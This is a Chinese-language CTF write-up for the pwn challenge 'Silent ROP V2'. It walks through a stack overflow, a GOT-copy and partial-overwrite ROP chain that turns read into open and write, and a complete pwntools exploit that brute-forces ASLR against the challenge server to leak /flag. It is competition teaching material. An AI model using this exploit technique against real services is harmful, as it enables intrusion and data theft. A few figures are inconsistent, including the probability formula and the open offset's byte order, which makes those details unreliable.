# Silent ROP V2 — CyberSpace CTF 2024 Writeup

## 题目信息
- **比赛：** CyberSpace CTF 2024 (CSCTF'24)
- **类别：** pwn
- **难度：** hard（官方 37 solves）
- **作者：** Bex
- **协议/端口：** tcp / 1337
- **题目简介：** "Maybe you can remember K3RN3LCTF from 2021 now its time for silent-ROP`s_revenge"
- **附件：** `handout_silentropv2.zip`（含 `chal` 二进制和 `README.md`）
- **官方说明：** 官方仓库中标注 "We will not release the intended solution. A revenge might be incoming…"，即未给出官方题解。本 writeup 基于公开的解题脚本整理而成。

> 题目名为 "silent-ROP"，因为 `init()` 会 `fclose(stdout)` —— 输出流被关闭，无法通过常规的 `puts/printf/write(1, …)` 回显数据。整道题就是在 "stdout 已死" 的前提下完成 ROP 取 flag。

---

## 1. 二进制保护与分析

```
Arch:       amd64-64-little
RELRO:      Full RELRO      ← GOT 完全只读，不能改写 GOT
Stack:      No canary found ← 栈溢出可直接覆盖返回地址
NX:         NX enabled      ← 不能执行 shellcode
PIE:        No PIE (0x400000)← 地址固定，可直接用 binary 内 gadget
SHSTK/IBT:  Enabled         ← classic ROP 仍可用（ret 不受 IBT 影响）
Stripped:   No
```

可用的 PLT 函数（仅三个）：
- `read@plt  = 0x401074`  （`read@got = 0x403fe0`）
- `setvbuf@plt = 0x401084`
- `fclose@plt = 0x401064`

> 关键：**没有 `open`、`write`、`puts`、`system` 的 PLT 项**，且 Full RELRO 让 GOT 不可写，常规的"改写 `read@GOT` 把它变成 `system`"行不通。

### 1.1 关键函数（从 `objdump -d -M intel chal` 中读出）

```asm
init:
  401176: endbr64
  ...    setvbuf(stdin, 0, _IONBF, 0)   ; stdin 取消缓冲
  ...    fclose(stdout)                ; ★ stdout 被关闭 ★
  ...    ret

vuln:
  4011af: endbr64
  4011b3: push rbp
  4011b4: mov  rbp, rsp
  4011b7: sub  rsp, 0x10              ; 16 字节局部缓冲
  4011bb: lea  rax, [rbp-0x10]
  4011bf: mov  edx, 0x400              ; 长度 1024
  4011c4: mov  rsi, rax
  4011c7: mov  edi, 0
  4011cc: call read@plt                ; read(0, buf, 0x400) → 栈溢出!
  4011d8: leave; ret

main:
  ...    call init
  ...    call vuln
  ...    ret
```

`vuln()` 中：缓冲 16 字节、`push rbp` 占 8 字节，故 padding = **24 字节**即可覆盖到返回地址。

### 1.2 `gift()` —— 题目送的 gadget 仓库

```asm
gift:
  4011e2: pop  rdx                  ; ret   ← pop rdx; ret
  4011e5: mov  [rdi], rdx          ; ret   ← 写 rdx 到 [rdi]
  4011e9: mov  rdi, [rdx]          ; ret   ← 读 [rdx] 到 rdi（关键！）
  4011ed: mov  [rdx+rsi*1], rdi    ; ret   ← 写 rdi 到 [rdx+rsi]
  4011f2: mov  rdx, rdi            ; ret
  4011f6: add  rdi, rdx            ; ret
  4011fa: mov  [rsp+rdx*1], rdi    ; ret   ← ★ 把 rdi 写到栈上 rsp+rdx 处 ★
  401200: pop  rbp                 ; ret
```

另外 `__libc_csu_init` 末尾提供了经典 gadget：
- `0x401291: pop rsi ; pop r15 ; ret`
- `0x401293: pop rdi ; ret`

---

## 2. 解题思路总览

由于：
1. stdout 已被 `fclose`，不能 `write(1, ...)`；
2. 没有 `open/write` 的 PLT；
3. Full RELRO，GOT 不可改写。

可行思路：**"拷贝 GOT 中已解析的 libc 地址 → 在 BSS 上局部覆盖低 2 字节 → 把改好的地址 push 回栈上当 ret 目标"**。

具体来说：
- `read@GOT` 里存的就是 libc 中 `read` 的真实地址。
- 用 `mov rdi, [rdx]; ret`（rdx = `&read@GOT`）把这个 libc 地址读进 `rdi`，再用 `mov [rdx+rsi], rdi; ret` 把它写到 BSS 上某块缓冲区。
- 然后调用 `read(0, bss_buf, 2)` 往这个 8 字节地址的最低 2 字节里写**自定义内容** —— 把 libc `read` 地址改写成 libc `open` / `write` 的地址。
- 再用 `mov rdi, [rdx]; ret` 把改写后的地址读到 `rdi`，用 `mov [rsp+rdx], rdi; ret` 写到栈上稍远位置，使其作为后续 `ret` 的目标，相当于"调用"该 libc 函数。

最终链路：
1. `read(0, flag_file, 5)` —— 把字符串 `"/flag"` 写到 BSS；
2. 把 `read@GOT` 的内容复制到 `open_buff` 与 `write_buff` 两块 BSS 缓冲；
3. `read(0, open_buff, 2)` —— 写入 `\x00\x2f`，把 `read` 改写成 `open`；
4. `read(0, write_buff, 2)` —— 写入 `\x80\x32`，把 `read` 改写成 `write`；
5. 把 `open_buff` 的值"塞"到栈上当 ret 地址，并配好 `rdi=&"/flag"`, `rsi=0` → `open("/flag", 0)`。
   - 因为 stdout（fd 1）已经被关闭，新打开的 `/flag` 会拿到 **fd 1**；
6. `read(1, flag_buffer, 0xff)` —— 从 fd 1 把 flag 内容读回 BSS；
7. 把 `write_buff` 的值塞到栈上，配好 `rdi=2`(stderr), `rsi=flag_buffer`, `rdx=0xff` → `write(2, flag_buffer, 0xff)`。
   - socat 把 stdin/stdout/stderr 都重定向到同一个 socket，所以 **`write(2, ...)` 也能把数据发回给我们**（即便 stdout 已死，stderr 仍连着 socket）。

### 2.1 关于为什么要爆破

ASLR 随机化了 libc 基址，但**最低 12 位（页内偏移）固定**。我们只覆盖地址的低 2 字节（16 位）来从 `read` 变成 `open` / `write`：
- 低 12 位由 libc 函数自身的偏移决定（可从 libc 中查到），写死即可；
- 中间那 **1 个 nibble（4 bit）** 是 ASLR 随机的，必须爆破。

由于 `open` 和 `write` 共享同一个 libc 基址（即那个随机 nibble 是同一处），所以**只要中一次，两个函数同时命中**，每轮成功率约 1/16。脚本里循环 `8**2 = 64` 次，约 (1 − 15/16)^64 ≈ 98.4% 能拿到 flag。

> `open` 在 libc 里离 `read` 的偏移正好落在低 16 位为 `0x002f` 的页内位置；`write` 在低 16 位为 `0x3280` 的位置。这两个数值在不同 libc 上可能略有不同，但 Ubuntu 22.04 的 glibc（题目 Dockerfile 使用 `ubuntu:22.04`）中即为这两个值。

---

## 3. 关键 gadget 与地址一览

| 名称 | 地址 | 备注 |
|---|---|---|
| `pop rdi; ret` | `0x401293` | 来自 `__libc_csu_init` |
| `pop rsi; pop r15; ret` | `0x401291` | 来自 `__libc_csu_init` |
| `pop rdx; ret` | `0x4011e2` | 来自 `gift` |
| `mov rdi, [rdx]; ret` | `0x4011e9` | 读取指针内容到 rdi |
| `mov [rdx+rsi*1], rdi; ret` | `0x4011ed` | 把 rdi 写到 [rdx+rsi] |
| `mov [rsp+rdx*1], rdi; ret` | `0x4011fa` | **把 rdi 当作 ret 地址写进栈上 rsp+rdx 处** |
| `read@plt` | `0x401074` | |
| `read@got` | `0x403fe0` | 存放 libc `read` 真实地址 |
| BSS `flag_file` | `0x404500` | 放 `"/flag"` 字符串 |
| BSS `open_buff` | `0x404550` | 复制后改写为 libc `open` 地址 |
| BSS `write_buff` | `0x404575` | 复制后改写为 libc `write` 地址 |
| BSS `flag_buffer` | `0x404450` | 读回的 flag 内容 |

> 这些 BSS 地址都落在二进制 data 段可写区域，且彼此间隔足够远不会互相覆盖。

---

## 4. ROP 链逐段拆解

### 4.0 Padding
```python
payload  = b'A' * 24           # 16 字节缓冲 + 8 字节 saved rbp
```

### 4.1 把 `"/flag"` 字符串写到 `flag_file`
```python
payload += p64(pop_rdi) + p64(0)
payload += p64(pop_rsi_r15) + p64(flag_file) + p64(0)
payload += p64(pop_rdx)  + p64(5)
payload += p64(read_plt)         # read(0, flag_file, 5)
# 后续发送 b'/flag' 完成
```

### 4.2 把 `read@GOT` 的内容（= libc read 地址）复制到 `open_buff`
```python
payload += p64(pop_rdx) + p64(read_got)
payload += p64(mov_rdi_rdx)       # rdi = *read@GOT = libc read

payload += p64(pop_rdx)       + p64(open_buff)
payload += p64(pop_rsi_r15)  + p64(0) + p64(0)
payload += p64(mov_rdxrsi_rdi)     # *open_buff = rdi  (libc read addr)
```

### 4.3 同样复制一份到 `write_buff`
```python
payload += p64(pop_rdx) + p64(read_got)
payload += p64(mov_rdi_rdx)

payload += p64(pop_rdx)       + p64(write_buff)
payload += p64(pop_rsi_r15)  + p64(0) + p64(0)
payload += p64(mov_rdxrsi_rdi)
```

### 4.4 改写 `open_buff` 的低 2 字节，把它变成 `open`
```python
payload += p64(pop_rdi)      + p64(0)
payload += p64(pop_rsi_r15)  + p64(open_buff) + p64(0)
payload += p64(pop_rdx)      + p64(2)
payload += p64(read_plt)         # read(0, open_buff, 2)
# 后续发送 b'\x00\x2f'  → 低 16 位 = 0x2f00 → 变成 libc open
```

### 4.5 改写 `write_buff` 的低 2 字节，把它变成 `write`
```python
payload += p64(pop_rdi)      + p64(0)
payload += p64(pop_rsi_r15)  + p64(write_buff) + p64(0)
payload += p64(pop_rdx)      + p64(2)
payload += p64(read_plt)         # read(0, write_buff, 2)
# 后续发送 b'\x80\x32'  → 低 16 位 = 0x3280 → 变成 libc write
```

### 4.6 调用 `open("/flag", 0)`
```python
# 把 open_buff 的值（= libc open）读到 rdi
payload += p64(pop_rdx) + p64(open_buff)
payload += p64(mov_rdi_rdx)

# 把 rdi 写到 [rsp + 8*7]，即往后数第 7 个 quad —— 此处稍后会被 ret 弹出当作返回地址
payload += p64(pop_rdx) + p64(8 * 7)
payload += p64(mov_rsprdx_rdi)

# 配 open 的参数
payload += p64(pop_rdi)     + p64(flag_file)     # const char *pathname = "/flag"
payload += p64(pop_rdx)     + p64(644)            # 占位，对 open 无意义
payload += p64(pop_rsi_r15) + p64(0) + p64(0)     # int flags = O_RDONLY
payload += p64(0)                                 # ← 这一格就是被前面 mov_rsprdx_rdi 写入的 open 地址
```

### 4.7 调用 `read(1, flag_buffer, 0xff)` 把 flag 读回 BSS
```python
payload += p64(pop_rdi)     + p64(1)              # fd = 1（刚 open 出来的）
payload += p64(pop_rsi_r15) + p64(flag_buffer) + p64(0)
payload += p64(pop_rdx)     + p64(0xff)
payload += p64(read_plt)
```

### 4.8 调用 `write(2, flag_buffer, 0xff)` 把 flag 发回 socket
```python
payload += p64(pop_rdx) + p64(write_buff)
payload += p64(mov_rdi_rdx)

payload += p64(pop_rdx) + p64(8 * 7)
payload += p64(mov_rsprdx_rdi)

payload += p64(pop_rdi)     + p64(2)              # fd = 2（stderr = socket）
payload += p64(pop_rdx)     + p64(0xff)
payload += p64(pop_rsi_r15) + p64(flag_buffer) + p64(0)
payload += p64(0)                                 # ← 这里被写入 libc write 地址
payload += b'AAAAAAAA'                            # 触发段错误，确保连接 EOF
```

---

## 5. 完整解题脚本

```python
from pwn import *
import time

bin_path = './chal'
elf = context.binary = ELF(bin_path)

rop = ROP(elf)
pop_rdi     = rop.find_gadget(["pop rdi", "ret"])[0]
pop_rsi_r15 = rop.find_gadget(["pop rsi", "pop r15", "ret"])[0]
pop_rdx     = rop.find_gadget(["pop rdx", "ret"])[0]

# BSS 缓冲区
flag_file   = 0x404500   # 放 "/flag"
open_buff   = 0x404550   # 改写后的 libc open 地址
write_buff  = 0x404575   # 改写后的 libc write 地址
flag_buffer = 0x404450   # 读回 flag

# gift() 里的关键 gadget
mov_rdi_rdx    = 0x4011e9  # mov rdi, [rdx]          ; ret
mov_rdxrsi_rdi = 0x4011ed  # mov [rdx+rsi*1], rdi    ; ret
mov_rsprdx_rdi = 0x4011fa  # mov [rsp+rdx*1], rdi    ; ret

read_plt = elf.plt['read']
read_got = elf.got['read']

payload  = b'A' * 24

# 4.1 把 "/flag" 字符串写到 flag_file
payload += p64(pop_rdi)     + p64(0)
payload += p64(pop_rsi_r15) + p64(flag_file) + p64(0)
payload += p64(pop_rdx)     + p64(5)
payload += p64(read_plt)

# 4.2 复制 read@GOT 内容到 open_buff
payload += p64(pop_rdx) + p64(read_got)
payload += p64(mov_rdi_rdx)
payload += p64(pop_rdx)     + p64(open_buff)
payload += p64(pop_rsi_r15) + p64(0) + p64(0)
payload += p64(mov_rdxrsi_rdi)

# 4.3 复制 read@GOT 内容到 write_buff
payload += p64(pop_rdx) + p64(read_got)
payload += p64(mov_rdi_rdx)
payload += p64(pop_rdx)     + p64(write_buff)
payload += p64(pop_rsi_r15) + p64(0) + p64(0)
payload += p64(mov_rdxrsi_rdi)

# 4.4 局部覆盖 open_buff 低 2 字节 → 变 libc open
payload += p64(pop_rdi)     + p64(0)
payload += p64(pop_rsi_r15) + p64(open_buff) + p64(0)
payload += p64(pop_rdx)     + p64(2)
payload += p64(read_plt)

# 4.5 局部覆盖 write_buff 低 2 字节 → 变 libc write
payload += p64(pop_rdi)     + p64(0)
payload += p64(pop_rsi_r15) + p64(write_buff) + p64(0)
payload += p64(pop_rdx)     + p64(2)
payload += p64(read_plt)

# 4.6 把 open_buff 推到栈上当 ret 目标，调用 open("/flag", 0)
payload += p64(pop_rdx) + p64(open_buff)
payload += p64(mov_rdi_rdx)
payload += p64(pop_rdx)     + p64(8 * 7)
payload += p64(mov_rsprdx_rdi)
payload += p64(pop_rdi)     + p64(flag_file)
payload += p64(pop_rdx)     + p64(644)
payload += p64(pop_rsi_r15) + p64(0) + p64(0)
payload += p64(0)   # 被 mov_rsprdx_rdi 写入的 open 地址落在这里

# 4.7 read(1, flag_buffer, 0xff)
payload += p64(pop_rdi)     + p64(1)
payload += p64(pop_rsi_r15) + p64(flag_buffer) + p64(0)
payload += p64(pop_rdx)     + p64(0xff)
payload += p64(read_plt)

# 4.8 把 write_buff 推到栈上，调用 write(2, flag_buffer, 0xff)
payload += p64(pop_rdx) + p64(write_buff)
payload += p64(mov_rdi_rdx)
payload += p64(pop_rdx)     + p64(8 * 7)
payload += p64(mov_rsprdx_rdi)
payload += p64(pop_rdi)     + p64(2)
payload += p64(pop_rdx)     + p64(0xff)
payload += p64(pop_rsi_r15) + p64(flag_buffer) + p64(0)
payload += p64(0)   # 被 mov_rsprdx_rdi 写入的 write 地址落在这里
payload += b'AAAAAAAA'  # 触发段错误以让连接 EOF

# 爆破那个随机 nibble
for i in range(8 ** 2):
    p = remote('silent-rop-v2.challs.csc.tf', 1337)
    # 本地调试：p = process(bin_path)

    p.sendline(payload)
    time.sleep(0.2)
    p.send(b'/flag')          # 给 4.1 的 read
    time.sleep(0.2)
    p.send(b'\x00\x2f')       # 给 4.4 的 read：低 16 位 = 0x2f00 → open
    time.sleep(0.2)
    p.send(b'\x80\x32')       # 给 4.5 的 read：低 16 位 = 0x3280 → write

    print(p.recvall())        # 中了一次就能在 stderr 收到 flag
    p.close()
```

> 注意 `p.sendline(payload)` 在 payload 后面追加了一个 `\n`。题目用 `read(0, buf, 0x400)`，缓冲区很大，多一个换行无影响，反而可以保证服务器收到完整数据。也可改成 `p.send(payload)`。

---

## 6. 运行结果

成功命中那个随机 nibble 后，会在 socket 上收到类似下面的内容：

```
***REDACTED***\n...garbage...
```

提交后通过。Flag 实际值已脱敏：`***REDACTED***`。

> Flag 文本主题是 "Full RELRO 也拦不住我们做 dl_resolve" —— 尽管本解法严格说不是经典 ret2dlresolve，但思路相近：绕过 RELRO 限制、动态构造对 libc 函数的调用。Flag 全文已省略，记为 `***REDACTED***`。

---

## 7. 关键技巧回顾

1. **`fclose(stdout)` 让 stdout 死掉** —— 但 socat 把 stderr 也重定向到 socket，所以 `write(2, ...)` 仍可回传数据。题目名 "silent ROP" 即来源于此。
2. **Full RELRO → 改写 GOT 走不通** —— 但是 `read@GOT` 本身可读，可以把它里面的 libc 地址 **拷贝到 BSS**。
3. **BSS 上的副本可写** —— 用 `read(0, bss_buf, 2)` 对它的低 2 字节做 **partial overwrite**，把 `read` 的地址改成 `open` / `write`。
4. **`mov [rsp+rdx], rdi; ret` gadget** —— 把改好的地址"塞回"到栈上当 ret 目标，相当于一次间接 call。这是本题最核心的 gadget。
5. **`open("/flag", 0)` 拿到 fd 1** —— 因为 stdout 被 `fclose`，新打开的文件占用 fd 1，随后的 `read(1, ...)` 就是读 flag 内容。
6. **爆破 1 个 nibble（成功率 1/16）** —— 因为 ASLR 只随机化基址的中间位，低 12 位与高 28 位都是确定值，覆盖 2 字节后只剩中间 4 bit 不确定。

---

## 8. 参考链接

- 官方题目仓库（未给出官方解）：<https://github.com/OfficialCyberSpace/CSCTF-2024/tree/main/pwn/silent_ropv2>
- 公开解题脚本（本 writeup 主要参考来源）：<https://github.com/zwrh/ctf-writeups/tree/main/cyberspace/silent-rop-v2>
- K3RN3LCTF 2021 原版 silent-ROP：<https://ctftime.org/task/18027>
- 题目原作者：Bex